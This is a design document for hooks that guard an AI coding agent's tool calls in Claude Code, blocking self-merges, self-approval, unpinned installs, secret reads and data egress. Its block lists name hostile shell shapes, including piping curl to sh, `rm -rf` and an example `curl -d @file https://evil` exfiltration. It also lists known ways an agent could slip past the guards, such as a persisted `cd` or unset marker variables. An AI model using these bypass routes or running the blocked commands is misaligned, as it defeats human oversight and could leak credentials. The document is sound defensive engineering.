# Claude Code Hooks

Project-scoped hooks configured in `.claude/settings.json`. They guard Claude's real-time tool calls before execution — unlike git pre-commit hooks, **the model cannot bypass them** (no `--no-verify` equivalent). This is why `settings.json` can ship `permissions.defaultMode: bypassPermissions`: the bypass is *earned* by these hard blocks running in every mode.

Distilled from a production Claude Code hook suite — in production 2026-06-23 → 2026-07-03; v2 hardening (prose-stripping, branch-scoped push guard) verified by an 18-case battery in that build's post-launch retrospective, expanded here into the permanent `test_hooks.py`.

> **Bootstrap order warning:** hook wiring hot-loads the instant `settings.json` is written, and a missing hook script **blocks every tool call** (fail-closed). Create the scripts in `.claude/hooks/` *first*, write `settings.json` *last*. A missing python3 *interpreter* is also fail-closed — the PreToolUse wiring wraps the command in `command -v python3 … || exit 2`, so a machine without python3 blocks everything instead of silently running unguarded.

---

## PreToolUse — `pre-tool-use.py`

Runs before every tool call. Exit 2 = block with reason **on stderr** — for a
blocking exit 2 Claude Code relays *only* stderr to the model and ignores stdout, so
a reason printed to stdout is silently lost (a production lesson; the battery
asserts the stream). Exit 0 = allow. An *internal* hook error **fails closed**: a
crash would otherwise exit 1, which Claude Code treats as a non-blocking error — the
tool would run — so the guards run inside a boundary that converts any uncaught
exception to exit 2. (Malformed harness *stdin* still fails open by design — a broken
payload must not brick every tool call. An input nested too deep to read is not that: the
session wrote it, so the call is refused, KIT-984.)

**Running out of time fails closed too (KIT-684).** Claude Code treats a hook that runs
past its `timeout` (10 seconds in `.claude/settings.json`) as a non-blocking error and runs
the tool unjudged, so one stuck `git` (a locked repository, a slow mount) would switch every
guard off for that call. Each `git` and `gh` call has its own timeout, but they add up, so
the hook keeps a 7-second deadline of its own, armed as it starts: a call it could not judge
in time is refused, and the message names the deadline. The interrupted subprocess is killed
on the way out. A 1-second backstop writes the reason and exits 2 if that unwinding ever
stalls. The battery stages a `git` that hangs and checks the refusal arrives inside the
settings timeout, that every subprocess call has a timeout, and that the deadline and
backstop end at least a second before the settings timeout.

**Session root:** the anchor is `CLAUDE_PROJECT_DIR` (falling back to the hook file's
location), **widened to the worktree the session's transcript folder names** — the
payload's `transcript_path` lives under `~/.claude/projects/<launch dir, non-alphanumerics
→ "-">/`, which no tool call moves. It must match exactly one existing worktree of the
anchor's own repo, or the anchor stands. This matters because, from Claude Code 2.1.286,
the desktop app sets `CLAUDE_PROJECT_DIR` to the repository's **main checkout** for a
session working in a worktree: read alone, every desktop session was "on `main`"
(KIT-214, `docs/adr/2026-10-10-session-root-from-the-transcript-folder.md`). The same
resolver sits in `stop-pr-check.py` and `session-start.py`, byte-identical (the battery
checks). When it cannot tell, the hooks say so: a note on branch and cross-worktree
blocks, a once-per-session Stop notice that nothing was checked, and a SessionStart
warning to the person when the guards will judge a different checkout than the one
the session started in.

The root is further **widened to the payload's `cwd` only when both** (a) the payload carries
`agent_id` — which the CLI sets only for a subagent — and (b) that cwd's git toplevel
shares a `--git-common-dir` with the anchor, i.e. it is a sibling *worktree of the same
repo*. Hooks are invoked via `$CLAUDE_PROJECT_DIR/...`, which a **subagent inherits from
its parent** — anchoring on it alone falsely cross-worktree-blocked subagents inside
their own SDK-created worktrees, evaluated the *parent's* branch, and let a subagent
write into the parent's checkout unblocked.

**The payload's `cwd`, not the hook process's (KIT-242).** The desktop app starts every
hook process in the main checkout, so that cwd named the main checkout for every
subagent. An isolated subagent was then judged as the main checkout in its own worktree
(measured 11 Nov: its transcript records its worktree as `cwd`, while the block named
the main checkout). The process cwd is now only the fallback for a harness that sends no
`cwd`. A subagent on the harness's `worktree-agent-<id>` branch then meets the naming
guard and is told to rename it, like any codename branch.

The cwd is deliberately *not* trusted on its own: the hook is spawned with the current
session cwd, and the Bash tool writes the shell's resulting directory back into that
state, so a **persisted `cd` moves it**. A cwd-derived root would therefore let
`cd ~/any-other-checkout` switch off the branch, branch-naming and cross-worktree
guards for the rest of the session. Five battery cases pin both directions (a genuine
subagent is allowed in its own worktree; a main session or a foreign-repo cwd never
widens anything).

### Universal guards (keep in every project)

**NotebookEdit is a write (KIT-673).** Every row below that names Edit/Write judges a
NotebookEdit too: the branch and branch-naming guards, the cross-worktree guard, the `.env`
and credential-file names, and the secret values. A NotebookEdit names its file
`notebook_path` and its text `new_source`, so a guard that read only `file_path` and the
content let a notebook edit on `main`, into another checkout, or with a key in a cell
straight through. The pipeline's ticket-branch guard judges it the same way.

**Any call that carries a shell command is a Bash call (KIT-984).** Every row below that
names Bash reads the command a call *carries*, whatever the tool is called. Monitor and the
desktop app's terminal each run one, and used to run it unread. So can a tool nobody has
heard of yet, so any other tool is read for one: a `command`, `cmd` or `argv`, a program
beside its `args`, a list of lines, however deep in the input. A command that is only
*written down* runs nothing and is not read: one a page keeps for a person to run (`data`,
`payload`), or a helper's answer to the session that asked. One function reads it
(`_shell_call`) and hands every rule the same text, and a battery case fails if a rule asks
for the tool's name again. A known shell tool whose `command` is not text is refused. The
app's terminal opens in a folder of its own, so a commit or a new branch there is judged by
that folder. **Not read either:** a command in a field with another name (`script`, `code`,
`text`), one typed into a program that is already running, and the folder of a terminal tab
that is used again.

| What it blocks | Tool | Why |
|---|---|---|
| **Editing the hooks themselves** — `pre-tool-use.py`, `audit.py`, `stop-pr-check.py`, `session-start.py`, `session-end.py`, `.claude/settings.json`, `.claude/settings.local.json` | Edit/Write/NotebookEdit, **and** Bash mutations (`>`, `tee`, `sed -i`, `cp`/`mv`/`rm`, `chmod`/`chown`/`awk`, `git checkout/restore/reset/clean/stash/apply/rm/mv`, *any* `python`/`node`/`ruby` invocation naming a protected path). A verb counts where the line **runs** it, with the protected path among that command's own words, and not where the line only names it: `grep -n install <hook>`, a `cat` of a hook under a folder named `install-guard` and `git log --grep=reset -- <hook>` are reads and pass. A line the shell lexer does not read reliably (a heredoc, `$(…)` or backticks, `$'…'`, a bracket outside quotes) is judged as before, by the verb anywhere on it | Otherwise every block below is theater — Claude could just rewrite the guard away or unwire it in settings (`settings.local.json` overrides project scalars, so writing it could neutralize every guard for future sessions). `session-start.py` and `session-end.py` are no guards, but each runs after the session could edit it, outside the Bash sandbox: SessionStart on every resume (KIT-463), SessionEnd when the session ends (KIT-460). These files are **human-only**: to change one, Claude composes + validates a scratch copy and prints a terminal command for the human to run. Reads (`cat`/`grep`/Read) are allowed; an unresolvable target path fails **closed**. A first line, not a sandbox — the real backstop is still git + review |
| Edit/Write while on `main`/`master` | Edit/Write | Forces the feature-branch workflow automatically (`docs/COLLABORATION.md`) — keeps `main` clean for collaborators |
| `git commit` while on `main`/`master` | Bash | Same — no direct commits to `main` |
| A `git commit` that would **land in another checkout** of this repository on `main`/`master` or a badly named branch — reached through a persisted `cd` (the payload's `cwd`), a `cd`/`pushd` earlier on the line, or `git -C <dir> commit` (KIT-237) | Bash | The row above judges the session's own root. A commit can still land in the main checkout through any of these, and `git -C <dir> commit` never matched the old `git commit` pattern at all. The block names the checkout and its branch. Only ever tighter: it never lifts the root's check. The hook **process's** cwd is never read, because the desktop app starts every hook in the main checkout. Another repository is never judged (the ops repo commits on its own `main`), and a detached HEAD is not either. Not read, so they get past it: `--git-dir`, a `$VAR` or `~user` path. Branch protection on GitHub stays the durable layer |
| Edit/Write/`git commit` on a branch not matching `<type>/<slug>` | Edit/Write, Bash | Forces a rename before work, so an auto-generated `claude/<codename>` worktree branch never lands unrenamed in a PR |
| **Stacking a branch or a PR** — cutting a branch whose start point carries commits no base branch has (`checkout -b`/`switch -c`/`git branch`/`worktree add`, **including the implicit start point**: branching again while HEAD is on a feature branch — how the 2026-09-20 stack grew); bringing another feature branch's work in (`merge`, `pull`, `rebase` onto it, `push HEAD:<other>`); basing a PR on a non-base branch (`gh pr create\|edit --base`, `gh api` to `/pulls`, `gh_fallback.py pr-create --base`, the `gh-merge-base` config). Also, as part of the config anchor: repointing `refs/remotes/origin/HEAD` (`symbolic-ref`, a fetch refspec into it), because this guard trusts it | Bash | **Every branch is cut from the base branch and merges back into it.** Squash-merging a base *rewrites* the base branch, so every PR stacked on it turns CONFLICTING at once — and GitHub runs **no checks at all** on a conflicted PR, so they read as "no checks reported", which looks like broken CI. A six-deep stack (#153←#154←#155←#156←#157←#158, 2026-09-20) cost five forced re-cascades and ended with four PRs closed. **Judged by content, not name:** a start point is fine when every commit it carries is already on a base branch (`git rev-list <start> --not <base tips>` is empty) — so a fresh `claude/<codename>` worktree branch, a tag or SHA on main, or a detached HEAD on main pass, and a branch with one commit of its own does not, whatever it is called (`feat/main` included). **Bringing the base in stays allowed** — `git fetch origin main && git merge origin/main` is what the conflict loop asks a session to run — as do rebasing onto the base, `rebase --onto origin/main <old-base>` (the way off a stack), and syncing a branch from its own remote copy (`git merge @{u}`, `git pull origin <this-branch>`). **Reads the raw command** through its own quote-aware lexer: comments, redirections (`2>&1`), heredoc bodies and line continuations are dropped, separators only split outside quotes, and `$(…)`, subshells, `sh -c` and literal `eval` are followed; linear in the command's length. **Fail direction:** a ref the hook cannot see (`$VAR`, `$(…)` output, `FETCH_HEAD`, `-`, `@{-N}`) fails *closed* with a message naming the literal ref to use; a checkout with no base branch to measure against, and any git failure while measuring, fail *open*. Base branches = `main`/`master` + `github.defaultBranch` from a **committed** `delivery.json` + the remote's recorded default (`origin/HEAD`) — never the worktree copy, **widening only**. Advisory like every Bash guard (19 of 28 adversarial spellings held); the durable halves are the Stop hook's `baseRefName` check and the `PR base` workflow |
| Edit/Write into a **different worktree** | Edit/Write | Target's owning worktree (via `git worktree list`) ≠ the **acting session's** (`CLAUDE_PROJECT_DIR`, widened to the worktree its transcript folder names, and to the cwd's worktree only for a genuine subagent in the same repo — see *Session root* above, so subagents are judged against *their* worktree, not the parent's, and a persisted `cd` cannot move the root). A write to another checkout (classically the main checkout, reached via a persisted `cd`) skips every branch guard and lands there **silently** — tests here still pass against the unmodified files. The block prints the corrected in-worktree path; fails open; same-worktree writes and paths outside the repo (scratchpad, `~/.claude`, `/tmp`) are unaffected |
| `rm -rf` / `rm --recursive` | Bash | Accidental mass deletion. Short-flag runs must *start* an argument token, so interior dashes in filenames (`rm build-for-prod.txt`, `rm probe-future-date.ts`) don't false-block — `rm -rf`/`-fr`/`-irf`/quoted `'-rf'` still do |
| `curl/wget \| sh` | Bash | Supply-chain attack vector |
| **Installing or fetching a package in a form no lockfile pins** — adding, updating or re-resolving (`npm install [pkg]`, bare `npm install`, `npm update`, `npm audit fix`, `npm init <initializer>`, `pnpm add`, `yarn add`, bare `yarn`, `bun add`, `pip install`, `python -m pip install`, `uv add`, `uv sync` without `--locked`, `poetry add`, `conda install`, `brew install\|upgrade\|tap`, `gem install`, `cargo install\|add`, `go get`, `go install x@v`, `deno add`), and fetch-and-run (`npx`/`npm exec`/`bunx` of a tool the project does not have, `pnpm dlx`, `uvx`, `pipx run`) | Bash | **A session installs only what a lockfile already pins.** An install runs other people's code as this account: a package's install scripts at once, and the package itself at first import. Under `bypassPermissions` a session could add a package, or run one straight from a registry with `npx` (which installs without its prompt in a shell with no terminal), unasked; and a model can name a package that does not exist, which is how a squatted name gets installed. So choosing which code arrives is the owner's step, like a merge: blocked → **print the command for the human**. **Allowed:** each tool's lockfile-faithful install (`npm ci`, `pnpm install --frozen-lockfile`, `yarn install --immutable`, `bun install --frozen-lockfile`, `uv sync --locked`, `poetry install`, `pip install --require-hashes -r <file>`), every read (`npm ls`, `npm audit`, `brew list`), removals, and `npx <tool>` when npm finds it without the registry: its command link in a `node_modules/.bin` at or above the command's directory, or the package or the project's own command in npm's local prefix, the first folder up with a `package.json` or a `node_modules` (the directory is the folder the call says its shell starts in, else the payload's `cwd`, moved by each literal `cd`; one the hook cannot read fails **closed**, and `npx --no` never downloads). `--help` or `-h` allows a command only among the tool's own options, before the first word that is not an option: `npm install --help` prints help, while `npx cowsay --help` still fetches `cowsay` and is judged like any other. **Reads the raw command** through the shell lexer, so a grep pattern, an echo or a commit message that only names an install is one word of another command; wrappers (`sudo`, `env`, `xargs`, `timeout`, `nice`, `doas` and the rest of the hook's `_WRAPPERS` table, each with its options that take a value), `sh -c`, `su -c`, `find -exec`, `$(…)`, `python -m pip` and `corepack <tool>` are followed. An install behind a wrapper that table does not list (`flock`, `parallel`) or inside a string another command runs (`env -S`, `watch`, `ssh`) gets past. A project whose sessions may add packages sets `INSTALL_GUARD_ON = False` in the hook, by a human's hand. **Advisory**, like every Bash guard, and not measured by the bypass battery: a tool named by a variable (a variable in its path alone does not hide it: `$DIR/npm install x` is blocked), an install inside a script or a `package.json` script, a value flag the table does not know placed before the subcommand, a tool or a subcommand the table does not list (`pip download`, `go run pkg@version`, `deno run <url>`, a system package manager such as `apt-get`), and a lockfile entry written by hand then installed with `npm ci` all get past it. What holds is review of the lockfile diff, CI's own clean install, `ignore-scripts` and the sandbox's network allowlist (`docs/adr/2026-12-23-a-session-installs-only-what-a-lockfile-pins.md`) |
| `git add planning/` | Bash | `planning/` is gitignored reference material; staging it would publish it |
| `git add .env*` (non-example) | Bash | Secrets leak via git |
| Any push naming `main`/`master` | Bash | Bypasses PR + CI gate |
| Bare `--force`/`-f` push (any branch) | Bash | Can clobber unseen remote commits; `--force-with-lease` is allowed on feature branches |
| `git commit`/`git push` on a branch whose PR is **MERGED** | Bash | Pushes there are silently stranded (GitHub stops syncing the head + running CI); fails open if `gh`/network can't verify |
| `gh pr merge` in any form except `--disable-auto`, **and the same merge sent straight to the API** (KIT-897): a write to `/pulls/<n>/merge` from `gh api`, `curl` or `wget` (the `-X`/`--method`/`--request` spellings they parse, and `curl -T`), and the GraphQL `mergePullRequest`, `enablePullRequestAutoMerge` and `enqueuePullRequest` mutations | Bash | **Merging is the human's action only** — Claude opens PRs and stops; `--auto` still means the agent caused the merge. A session that can push could merge a green PR in one API call, because branch protection decides *what* may merge, not *who*. Reads stay allowed: a PR, its checks, its merge state (a GET of the merge endpoint, a GraphQL query), and `disablePullRequestAutoMerge`, which only undoes an auto-merge. A method the hook cannot read on the merge endpoint fails closed. Advisory: a respelt path or mutation name, or a query held in a file, gets past it (`npm run test:bypass`) |
| **Approving a PR** — `gh pr review --approve` in every spelling (long, `-a`, pflag shorthand clusters like `-ab`, `--approve=true`), the **bare** `gh pr review`, `gh api`/GraphQL writes carrying `event: APPROVE`, and a hand-rolled `curl` at `/pulls/<n>/reviews` | Bash | **An approval is the human's action, for the same reason a merge is** — the same defect class as the label row below. An approval is not a status bit: it is a claim to the next reviewer that somebody *else* read the code, and under branch protection it can be the thing that unlocks the merge. A session holds Bash and a working `gh` credential, so self-approving is one command. Blocked → **print the command for the human**, exactly as for a hook edit. `--comment` and `--request-changes` stay allowed — neither manufactures a human signal — as do reading reviews and `--add-reviewer` (*asking* for a review is not giving one). The **bare** form fails closed because it picks its event at a prompt the hook cannot see, as does a `gh api` write whose event hides in an `--input` body. `api.github.com` is on the egress allowlist, so the `curl` spelling is caught here or nowhere. A shell denylist is never exhaustive: the durable half is a branch-protection rule that will not count the PR author's own review |
| Applying **or removing** a protected label — `gh pr\|issue edit --add-label`/`--remove-label`, `gh pr\|issue create --label`/`-l`, and `gh api` writes to `/issues/<n>/labels` | Bash | **An acknowledgement is the human's action, for the same reason a merge is.** The set is contract §6 verbatim — `hooks-change`, `agent:*`, `blocked:*`, `provenance:*` — so this GitHub path and the tracker path (§8) refuse the same labels. `hooks-change` is what turns *Hooks change guard* green, so a session that can apply it acknowledges its own guard-machinery change and deletes the signal telling a reviewer to look closely. The reachable target is not a hook (self-protection covers those) but **`test_hooks.py`, deliberately not self-protected** — weaken a battery case, self-acknowledge, and the PR reads as ordinary. Blocked → **print the command for the human**, exactly as for a hook edit. Reading/listing labels is free, so is any *unrelated* label (`bug`), and so is `gh label create` — *defining* a label is setup, not acknowledgement. A shell denylist is never exhaustive: the durable half is `scripts/check_grader_paths.py` checking **who** applied it |
| **A merge, an approval or a protected label by a connected tool** (KIT-984) — a tracker's, a code host's or the app's own. Today's names: Linear's `MergePullRequest`, `EnablePullRequestAutoMerge`, `SubmitPullRequestReview` and `UpdatePullRequest` (its `addLabels`), GitHub's `merge_pull_request`, `enable_pull_request_auto_merge`, `pull_request_review_write` and `issue_write`, and the desktop app's `set_auto_merge` | Any tool | The three rows above read a shell command, and each of these does the same with no shell in sight. **No tool is listed by name.** A name is its server's to change: when Linear renamed `merge_diff` to `MergePullRequest`, every fence that named the old one stopped matching without a sound. So the rule reads the *words* of a name, however they are joined, and then the input, and asks what they say is **done to a pull request**: merged, set to auto-merge, queued, approved. It refuses the act, never the word. **Where an order stands decides what it is about**, for a tool whose name says nothing of a pull request: a page's database, a document and a sheet are told to `merge` things all day, beside links to pull requests. There an order counts when the object it stands in, or one around it, points at a pull request and names nothing else to act on (a `path`, a `ref`, a `range`, a record). What is being *written* (`data`, `payload`, `properties`, `links`) gives no order, and the app's own tools, such as the one that hands back a helper's answer, are judged by their name. These pass: merging two issue labels, listing merged pull requests, reading a merge state, asking for a review, a review that comments or asks for changes, and turning auto-merge **off** (a tool that disables it, or `enabled: false` on one that switches it). **Fail direction:** a review whose decision the hook cannot read is refused, as the bare `gh pr review` is. One *created* with no event passes, because GitHub keeps it pending and shows it to nobody. A label given only by its ID is refused on a pull request, since an ID names nothing the hook can read: give the name. A code host's issue tools count, because a pull request is an issue there. A tracker's ticket does not: its labels are the pipeline guards' (below), and with no pipeline they are the person's. Advisory: what a name or a field does not say gets past it, and `docs/SECURITY.md` lists what the hook cannot see |
| **Running a gated kit script while removing an agent marker** — `scripts/pipeline_*.py`, `scripts/pr_conflict.py` or `scripts/sync_user_skills.py`, run as the command or by a Python interpreter, on a line that also has `env -u M` / `env --unset[=]M` / `env -i`, `unset M`, `export -n M`, or an empty `M=` / `M=''`, where M is `CLAUDECODE`, `CLAUDE_CODE_ENTRYPOINT`, `CLAUDE_PROJECT_DIR` or `AI_AGENT` (KIT-107) | Bash | Those scripts refuse to run where the markers are set, so a session cannot place its own dispatch pin, install or change the pipeline, or read the owner's stored credentials. A shell that removes the markers looks like the owner's own terminal to the script; only this hook sees the command. The block names the marker and tells the session to stop and report, not respell. A grep or cat that only names a script runs nothing and passes, and so does a scrubbed marker for any other command. The battery checks in lockstep that every script with an agent refusal is covered. **Advisory**, like every Bash pattern guard: a marker name held in a variable gets past it. The boundaries that hold are the role account's mode-600 files and the sandbox's deny-read of that home |
| Any Bash command **naming** a secret file — `.env*` (non-example), `*.pem`, `*.key`, `id_rsa`, `credentials` | Bash | Secrets entering Claude's context. A **path-target** match, not a reader-verb list: the old `cat/less/head/…` denylist let `xxd`, `od`, `strings`, `grep`, `base64`, `source .env.local && echo $VAR`, and `node -e 'readFileSync(".env.local")'` sail through. Fires wherever the path appears on the line; word-boundary lookarounds keep `process.env` / `obj.key` property access and `.env.example` from false-positives |
| **Egress/exfiltration shapes** — a network tool (`curl`/`wget`/`scp`/`sftp`/`nc`) targeting a **non-allowlisted host** *while* uploading (`-d`/`--data*`/`-F`/`-T`/`-X POST\|PUT\|PATCH`), sending an `@file` payload, splicing `$VAR` into the URL, or any `scp`/`nc` push | Bash | Under `bypassPermissions` an outbound `curl -d @file https://evil` runs unprompted. Allowlist is a **domain-boundary suffix** match (`evil-github.com` and `github.com.evil.tld` do *not* pass): localhost, `github.com`, `githubusercontent.com`, `anthropic.com`, `npmjs.org` + a fenced stack-specific slot (ships with `linear.app`, the issue-tracker API this kit's own sessions call; replace it with YOUR project's backends — the commented worked example beside it is a managed-backend host pair). Plain GETs/downloads stay allowed. **Why `linear.app` sits in the slot, enabled, rather than in the core or off:** it cannot ship *off* — `.claude/skills/setup-board/SKILL.md` tells a session to POST to `api.linear.app/graphql` for the seven operations Linear's MCP does not cover, and this file is self-protected, so a session that hit the block could not lift it; a kit that ships a skill tripping its own guard has a bug, not a default. It does not belong in the **core**, which is for hosts no project may remove — Linear is one tracker among many and the pipeline using it is optional (contract §2). The slot's usual cost, the kit's copy diverging from the shipped template, does not arise: the kit ships exactly **one** copy of this hook (there is no `templates/hooks/pre-tool-use.py`). What the placement does *not* buy is narrowing — it is a review label, not a second file, so the entry is live for every project instantiated from the kit, Linear or not. What it buys is a signpost that it is one line and yours to delete, which `BOOTSTRAP-PROMPT.md` step 2 now says out loud |
| Reading `.env*` (non-example), `*.pem`, `*.key`, `id_rsa`, `credentials` | Read | Same |
| Writing to `.env*` (non-example), `id_rsa`, `credentials` | Edit/Write | Only `.env.example` is committed; key/credential files are human-managed |
| Embedding secret values | Edit/Write | Regex patterns for Anthropic keys, OpenAI keys (project, service-account, admin and legacy shapes; KIT-42), DB URLs with passwords, private key blocks, AWS keys, GitHub tokens, raw JWTs, and the pipeline's own credentials (KIT-683): Linear API keys, Slack bot, user and app-level tokens, and GitHub fine-grained tokens. Those last come from one list, `scripts/secret_shapes.py`, which this hook cannot read (it reads no file a session can edit) but both batteries check: `test_hooks.py` that the hook refuses each and passes its near miss, and the secret scan's selftest that secretlint's real rules find each. A new pipeline credential goes on that list first, and both fail until both layers know it |

### Stack-specific guards (Supabase/Postgres — replace for your datastore)

| What it blocks | Why |
|---|---|
| `supabase db reset --linked` / `--db-url` | Wipes a **production** database — only the local (Docker) reset is allowed |
| `supabase projects delete` | Irreversible deletion of a hosted project |
| Remote `DROP`/`TRUNCATE`/`DELETE` SQL | Destructive SQL against a non-localhost `postgres://…@host`; run it only on the local DB via migrations |

Keep the *shape* when you swap datastores: local/disposable stays frictionless, remote/irreplaceable gets hard blocks.

> **v2 — guards match operations, not prose.** Quoted payloads of `-m/--message/--title/--body/-t/-b` are stripped before the danger patterns run, so `git commit -m "drop stale rows"` or a PR body *describing* `rm -rf` no longer false-positives. Message text is inert prose — never executed — so stripping loses no protection. `git commit -F <file>` / `--body-file` remain the norm for long text.

> Bash *operator* guards (redirects, `rm`, mutation verbs) are scoped per shell command: the pattern gap excludes `;`, `&`, `|`, so an unrelated later command on the same line isn't a false positive. The **secret-path guard is deliberately whole-command** — `wc x; grep KEY .env` is still a secret read, wherever the path sits.

### Pipeline guards — inert unless `delivery.json` exists

Six guards for the optional **agentic delivery pipeline** (`docs/PIPELINE-CONTRACT.md`:
tickets → Claude Code sessions → PRs). They are **off for every project that never
adopted the pipeline**, and off is not broken: the *only* discriminator is whether
`delivery.json` exists at the repo root, the existence test runs **before anything that
can fail**, and absence exits 0 with no output and no network. When the working tree has
no copy, one local `git cat-file` asks whether `HEAD` or the default-branch refs hold
one; if so the pipeline stays on, so `mv delivery.json x` does not switch the guards
off (KIT-241). When only `HEAD` holds it, that copy is read. A fail-closed
guard whose *precondition* is missing would take every manual project hostage — and
since the guard machinery is self-protected, the agent could not repair it (the
bootstrap-order lesson, `docs/LESSONS.md`).

**Everything these guards trust comes from the dispatcher, never from the session.** A
branch name, a PR body, a ticket comment, an env var and every file inside the worktree
are all agent-mutable, so:

- the pinned ticket, session mode and ticket snapshot are read from a **pin file outside
  the worktree** (`<pinsRoot>/<sha256(session root)[:16]>.json`, `pinsRoot` defaulting to
  `~/.claude/pipeline/pins`). `~` there is the account's home from the account database,
  never `$HOME`, which a session can move for the next one (KIT-240): a pin planted under
  a moved `$HOME` is not read;
- config **values** are read from the committed copy on the default branch
  (`git show origin/main:delivery.json`), never from the working-tree copy — a battery
  case pins that a fully disarmed working-tree `delivery.json` moves nothing. That only
  holds while the **ref** is not model-movable either, which is what the universal
  config-anchor guard below is for;
- states and labels are compared **by ID**, never by display name, so a rename in the
  tracker UI cannot silently desync a guard;
- every git (and `gh`) call the hook makes runs **without the session's `GIT_*`
  variables, and git reads no global config** (`GIT_CONFIG_GLOBAL` is the null device,
  so a `$HOME` or `$XDG_CONFIG_HOME` the session moved names nothing it reads; the
  account's own is not read either, since a dispatcher's sandbox denies reading home
  folders and git stops on a config it is not permitted to read). The dispatcher loads a worktree's env file into the next session (KIT-240), and a
  planted `GIT_DIR`, `GIT_OBJECT_DIRECTORY`, or malformed global git config used to make
  every git read answer from elsewhere or fail: with `delivery.json` moved aside that read
  as "the pipeline is off", and a planted `GIT_DIR` could hand the hook another
  repository's branch or config. (The transcript-folder resolver is the one call left as
  it was, because it must stay byte-identical in all three hooks.)

| Guard | Active when | What it blocks |
|---|---|---|
| **State transition / self-approval** | configured | Any tracker write setting a ticket to the configured `ready` state — **an approval is a human's action, and there is no in-session exception.** Only `epic/*` provenance ever auto-approves, and only *out of session* (contract §2, §5); the gate is `scripts/check_auto_approve.py`, which can read the epic and re-derive every condition from sources a session cannot write. `autonomy.autoApproveProvenance` configures **that** tier (§11) — this hook does not read it, and two paired battery cases (one config listing `epic`, one empty, same payload, same block) pin that it reads it in neither direction. The `ready` ID matches whatever the case of its letters. **And because it is matched by ID, a supervised session sets states by ID:** pinned, or on the dispatcher's lane, a tracker issue write that sets a state by anything else — a name (`state: "Ready"`), a state type (`unstarted`) — is refused, since the guard cannot tell it from `ready`. The IDs are `linear.stateIds` in the committed `delivery.json`; nothing the kit tells a session to do sets a state by name (`/work` and `/ship` move the own ticket through a safe-outputs `ticket-state` request, `/plan-epic` files with `stateIds.raw`). A person's session is not asked, and a project's `state` (its status) is not an issue's |
| **Protected-label** | configured + pinned, or on the dispatcher's lane (KIT-241) | Any tracker write **naming** a protected label — `agent:*`, `blocked:*`, `provenance:*`, or the exact `hooks-change` — matched by canonical key *and* by configured ID, in `add` and `remove` alike. A configured ID matches whatever the case of its letters, as the `ready` ID does. The label tools are tracker writes too: `create_issue_label`, `save_issue_label` and `save_project_label`, and the lifecycle verbs `retire_issue_label`, `restore_issue_label`, `retire_project_label` and `restore_project_label` — retiring `agent:blocked` takes it off the board as surely as removing it from a ticket. **This is the same set the gh/Bash path refuses, now enforced on the tracker-MCP path too** (`mcp__linear__save_issue(labels=[…])` cannot set one where `gh issue edit --add-label` is already blocked). `agent:*`/`blocked:*` are dispatcher-owned supervision (§6); `provenance:*` is the origin class — a session setting `provenance:human` fakes a human's signal and `provenance:agent` is the safe-outputs executor's to apply (§5, §8); `hooks-change` is a human's guard-change acknowledgement. Whole-field-value matching, so *asking* for a label in a comment is untouched. Key matching is what keeps it failing closed when `linear.labels.ids` resolves nothing |
| **No parent set from a ticket-confined session** (KIT-566) | configured + a `ticket`-mode pin, or on the dispatcher's lane | A tracker issue write that sets a parent (`parentId`, `parent_id`, `parent`, an object; null or blank sets none) is refused. The approve tier reads a ticket's live parent, so a re-parent under an epic that is already approved would release a ticket nobody approved. The own-ticket rule already caught a parent named by identifier, since the epic is a second ticket in the write; this closes the spelling it could not see, a UUID or an object. A planning-style session files children under its own epic and is not asked; a person's session is not asked either. Advisory, like every pattern guard here: the approve tier's own checks (`scripts/check_auto_approve.py`) are what hold |
| **Own-ticket-only writes** | configured + pinned, or on the dispatcher's lane (KIT-241) | Tracker mutations outside the session's own ticket (decision table below) |
| **AC integrity** | configured + pinned ticket, or on the dispatcher's lane (its own ticket) | Editing the session's **own in-progress** ticket's description / acceptance criteria / title — a `patch` (the Linear MCP's partial edit of the description) included. Review compares the PR against the snapshot taken at dispatch, so a session that can rewrite its own ACs can make scope creep look compliant — the ticket-layer twin of weakening a test assertion. Comments and status changes stay allowed |
| **Grader-path protection** | configured + pinned | Edit/Write **and** Bash mutations of `.github/workflows/**`, **`templates/workflows/**` and `templates/hooks/**`**, `delivery.json`, and every glob in `autonomy.riskPaths` — the machinery that decides whether the work is acceptable. Uses the *same* operator scaffold as self-protection (`>`, `tee`, `sed -i`, `cp`/`mv`/`rm`, `chmod`/`chown`/`awk`, `git checkout/restore/…`, any interpreter naming the path); reads and `git add` stay allowed. **Hook scripts and `settings*.json` remain blocked unconditionally, pipeline or not** — nothing here made that mode-conditional. **The staging mirrors are on the floor with the paths they mirror:** `templates/` holds the inert copies that *become* `.github/workflows/**` and `.claude/hooks/**` at bootstrap (`templates/README.md` is the activation table), so the staged bytes are the ones CI later runs holding repository secrets. Gating only the destination attaches the guard when a file becomes **visible** rather than when its contents are **decided**, and leaves the activation as a bare `git mv` that reads in review as "just a move". The rule, so the next mirror needs no patch: *for every floored path, its staging copy is floored with it.* `templates/README.md` and `templates/scripts/**` are not mirrors of a floored path and stay editable |
| **Ticket-branch** | configured + `branch.requireTicketId` | Edit/Write/`git commit` on a branch whose ticket segment isn't the pinned ID. The branch regex is lower-case only, so tracker IDs **must** be lower-cased (`feat/eng-123-token-refresh`) and the comparison is case-**in**sensitive |
| **Pin binding** | configured | A malformed pin, an unrecognized `pin_version`, a pin written for a **different worktree**, or — on a `ticket`-mode session — an **expired** one. A hard stop, not a warning. **An expiry is not an absence:** an absence means nothing ever bound this session (a human's ad-hoc session, which must not be bricked), while a lapse means a binding *was* issued for this worktree and its ticket, scope and branch can no longer be verified — §2 calls that broken. Reading a lapse as "unpinned" would switch five of six pipeline guards off and make **waiting** an escape. §2 scopes broken to `ticket` mode, so a lapsed `planning` pin keeps working — but the pin object is still read, so every constraint it carried stays on. **A deleted pin is not an absence either (KIT-674).** The dispatcher's ledger, `<pinsRoot>/ledger.jsonl`, sits beside the pins, outside the worktree, and holds a row for every pin written and every release. When its last row for this worktree is a pin row under a day old (the longest any kit dispatcher lets a pin live) and the pin is gone, the pin is **missing**: every write is refused, whatever the mode, with a message naming the pin file, the ledger row and the release command. A ledger the hook cannot read refuses every write too, because could not check is not absent. A person ends a binding with `scripts/pipeline_dispatch_local.py --release`, which records it in the ledger; a pin row more than a day old expects nothing, so an old dispatch whose release was never recorded never holds a worktree |
